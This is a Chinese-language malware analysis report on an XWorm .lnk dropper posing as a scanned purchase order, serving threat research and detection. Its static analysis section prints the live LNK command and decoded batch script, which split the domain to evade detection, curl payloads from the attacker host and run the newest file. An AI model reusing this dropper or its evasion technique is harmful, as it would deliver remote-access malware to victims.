# [sample] WinLNK_XWorm_2026Nov_ScancopyPOLNK_d4970278（XWorm 伪造外贸采购单与扫描件描述 `.lnk` 投递器：悬停提示 `Scancopy_pdf` + 十六进制分片与 `certutil` 解码拉取诱饵 PDF 及远控载荷）

* **攻击类型**：其他用户行为诱骗（Windows ShellLink 伪造采购扫描件诱饵与 LOLBin 静默投递 / LNK-to-Certutil-Curl Dropper） · 通过外贸采购单文件名与 `Scancopy16245847856352_pdf Document` 悬停描述结合 `shell32.dll` 图标诱导双击，利用四层相对路径上溯调用最小化 `cmd.exe`，释放十六进制编码批处理并经 `certutil -decodehex` 还原执行，同时打开远端诱饵 PDF 并通过 `curl` 拉取后续载荷
* **活跃时间与地区**：2026-11-11 首次捕获（原档案记录的 MalwareBazaar 收录时间） · 面向外贸采购与商务办公终端（Windows 桌面环境） · 样本文件体积 `2,504` 字节；原档案未披露具体感染数量与涉案金额
* **涉事软件与样本**：
  * **交付文件名与平台**：原档案记录的 MalwareBazaar 原始交付文件名为 `OrderPO_LG7658.lnk`（平台：Windows ShellLink `.lnk`；无 UAC 提权请求、假密码输入框或网页登录框）
  * **伪装对象与视觉字段**：ShellLink 描述字段（`Name/Description`）设为 `Scancopy16245847856352_pdf Document`，图标路径（`IconLocation`）设为 `shell32.dll`（索引 `21`）
  * **恶意家族**：`XWorm`（归档元数据及同类外贸采购单投递谱系标注为 `XWorm`；本地 `.lnk` 本身为第一阶段投递器，具体远控主体位于远端下载文件）
  * **外联与载荷端点（已去活）**：主控与下载域名 `hxxps://gatlex[.]com`；诱饵文档 `hxxps://gatlex[.]com/090426PI76[.]pdf`；二阶段载荷 `hxxps://gatlex[.]com/vxt[.]txt` 与 `hxxps://gatlex[.]com/yak[.]ico`
  * **本地构建痕迹**：`PropertyStoreDataBlock` 含 SID `S-1-5-21-3179391453-2675585272-2993820367-500`
  * **SHA-256**：`d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/XWorm_d497027812a5_d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/XWorm_d497027812a58777.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：采购单命名与 `Scancopy_pdf` 悬停注释视觉伪装

* **行为序列与强迫交互**：
  1. 攻击者以商务外贸采购单名义构造快捷方式（MalwareBazaar 归档记录原始交付文件名为 `OrderPO_LG7658.lnk`），瞄准企业采购与外贸业务人员的日常单据处理流程。
  2. 为提升文件管理器中的视觉拟真度，攻击者在 ShellLink 结构体中将 `IconLocation` 设置为系统库 `shell32.dll` 图标索引 `21`，并在 `Description` 备注字段写入 `Scancopy16245847856352_pdf Document`。当受害者将鼠标悬停于文件上或查看属性备注时，系统提示框会直接渲染出“扫描件 PDF 文档”描述文本以消除戒心。
* **真实诱骗原话 / 界面文案**：

> **【ShellLink 可见交付名与悬停备注（Description）文本】**
> * 原档案记录交付文件名：`"OrderPO_LG7658.lnk"`（外贸采购单据编号命名）
> * ShellLink 悬停描述（`Name/Description`）：`"Scancopy16245847856352_pdf Document"`（伪装为扫描件 PDF 文档）
> * ShellLink 图标字段：`shell32.dll`（索引 `21`）

#### 阶段 2：四层相对路径上溯静默调用 `cmd.exe` 与 `certutil` 还原批处理

* **行为序列与强迫交互**：
  1. 受害者双击文件后，ShellLink 头部的 `ShowCommand=7`（`SW_SHOWMINNOACTIVE`）控制窗口最小化运行，同时通过 `RelativePath` 字段设置的四层目录上溯路径 `..\..\..\..\Windows\system32\cmd.exe`（工作目录 `%TEMP%`）定位并启动系统命令行。
  2. 命令行以 `/q /c` 静默模式运行 `echo <hex_string> > %TEMP%\~v`，将一段完整十六进制编码的批处理脚本写入临时文件 `%TEMP%\~v`。
  3. 紧接着命令调用系统自带证书工具 `certutil -decodehex %TEMP%\~v %TEMP%\xvt.bat >nul` 将十六进制流解码还原为批处理文件 `%TEMP%\xvt.bat`，随即执行 `del /q %TEMP%\~v` 清理中间文件并运行 `%TEMP%\xvt.bat`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为最小化后台命令解码与临时脚本释放）。

#### 阶段 3：环境变量拼接域名打开诱饵 PDF 并借 `curl` 拉取多路文件

* **行为序列与强迫交互**：
  1. 还原后的 `%TEMP%\xvt.bat` 通过多组环境变量切片（`h1=htt`、`h2=ps://`、`h3=gat`、`h4=lex`、`h5=.com`、`q1=cu`、`q2=rl` 等）在运行时拼接出真实外联域名 `hxxps://gatlex[.]com` 与下载工具名 `curl`，规避静态规则对完整 URL 与 `curl` 关键字的直接匹配。
  2. 脚本首先执行 `start "" "https://gatlex.com/090426PI76.pdf"`，在前台直接拉起形式发票（PI）编号命名的诱饵 PDF 文档，使受害者误以为点击的确实是一份正常单据。
  3. 随后脚本 `pushd "%TEMP%"` 切换至临时目录，连续调用两次 `curl -s -J -O` 静默下载 `hxxps://gatlex[.]com/vxt[.]txt` 与 `hxxps://gatlex[.]com/yak[.]ico`（`-J` 参数允许沿用服务端 `Content-Disposition` 指定的真实文件名落盘）。
* **真实诱骗原话 / 界面文案**：原文未披露诱饵 `090426PI76.pdf` 内部正文文本（远程文件未随本单包实样本地落盘）。

#### 阶段 4：按时间戳逆序定位并后台执行最新落地载荷

* **行为序列与强迫交互**：
  1. 完成下载后，批处理脚本在 `%TEMP%` 目录下执行 `for /f "delims=" %%F in ('dir /b /a-d /o-d') do start "" /b "%%F"&goto :o`，按文件最后修改时间降序（`/o-d`）遍历非目录文件（`/a-d`），并以无新窗口的后台方式（`start "" /b`）直接启动排在首位（即刚下载落地的最新文件），随后通过 `goto :o` 跳出循环并 `popd` 恢复工作目录。
  2. 本地 `.lnk` 实样自身不包含 UAC 提权弹窗、假密码输入界面或网页登录框，全部远控或窃密逻辑均依赖于 `gatlex[.]com` 下发的远程载荷（远程文件未随本单包归档）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **ShellLink 结构与十六进制批处理还原实证**：
  * 本地 `.lnk` 样本全长 `2,504` 字节，头部 `LinkFlags = 0xfd`（启用 `HasLinkTargetIDList`、`HasName`、`HasRelativePath`、`HasWorkingDir`、`HasArguments`、`HasIconLocation`、`IsUnicode`），`ShowCommand = 7`（`SW_SHOWMINNOACTIVE`），`IconIndex = 21`（`shell32.dll`），`Name/Description = "Scancopy16245847856352_pdf Document"`，`RelativePath = "..\..\..\..\Windows\system32\cmd.exe"`，`WorkingDir = "%TEMP%"`。
  * 原始命令行参数及 `certutil -decodehex` 解码还原后的完整 `xvt.bat` 内容如下：
```bat
:: LNK Arguments 原始投递指令
/q /c (echo 736574206831...706f70640d0a)>%TEMP%\~v & certutil -decodehex %TEMP%\~v %TEMP%\xvt.bat >nul & del /q %TEMP%\~v & %TEMP%\xvt.bat

:: 十六进制解码还原后的 xvt.bat 明文内容
set h1=htt&set h2=ps://&set h3=gat&set h4=lex&set h5=.com&set i1=/vxt.txt&set v1=/yak.ico&set q1=cu&set q2=rl&set j2=%TEMP%
start "" "%h1%%h2%%h3%%h4%%h5%/090426PI76.pdf"
pushd "%j2%"
%q1%%q2% -s -J -O "%h1%%h2%%h3%%h4%%h5%%i1%"
%q1%%q2% -s -J -O "%h1%%h2%%h3%%h4%%h5%%v1%"
for /f "delims=" %%F in ('dir /b /a-d /o-d') do start "" /b "%%F"&goto :o
:o
popd
```
* **静态可证实边界**：
  * 本地 `.lnk` 字节可 100% 还原 `Scancopy_pdf` 伪装描述、十六进制写盘、环境变量分片拼接域名 `gatlex[.]com` 及 `090426PI76.pdf` / `vxt.txt` / `yak.ico` 下载启动链；由于远端服务器下发的二阶段负载未随单包落盘，`XWorm` 家族归属基于 MalwareBazaar 样本池与同期外贸采购单 LNK 投递谱系标注。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于本地归档实样二进制静态逆向与原样本档案整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915/](https://bazaar.abuse.ch/sample/d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915/)（来源池：`MalwareBazaar_Live`；原档案记录原始文件名 `OrderPO_LG7658.lnk`）
  * **SHA-256**：`d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/XWorm_d497027812a5_d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/XWorm_d497027812a58777.lnk`
  * **关联本地历史归档路径**：[d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d497027812a58777/d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.lnk)；[d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip)（解压密码：`infected`）
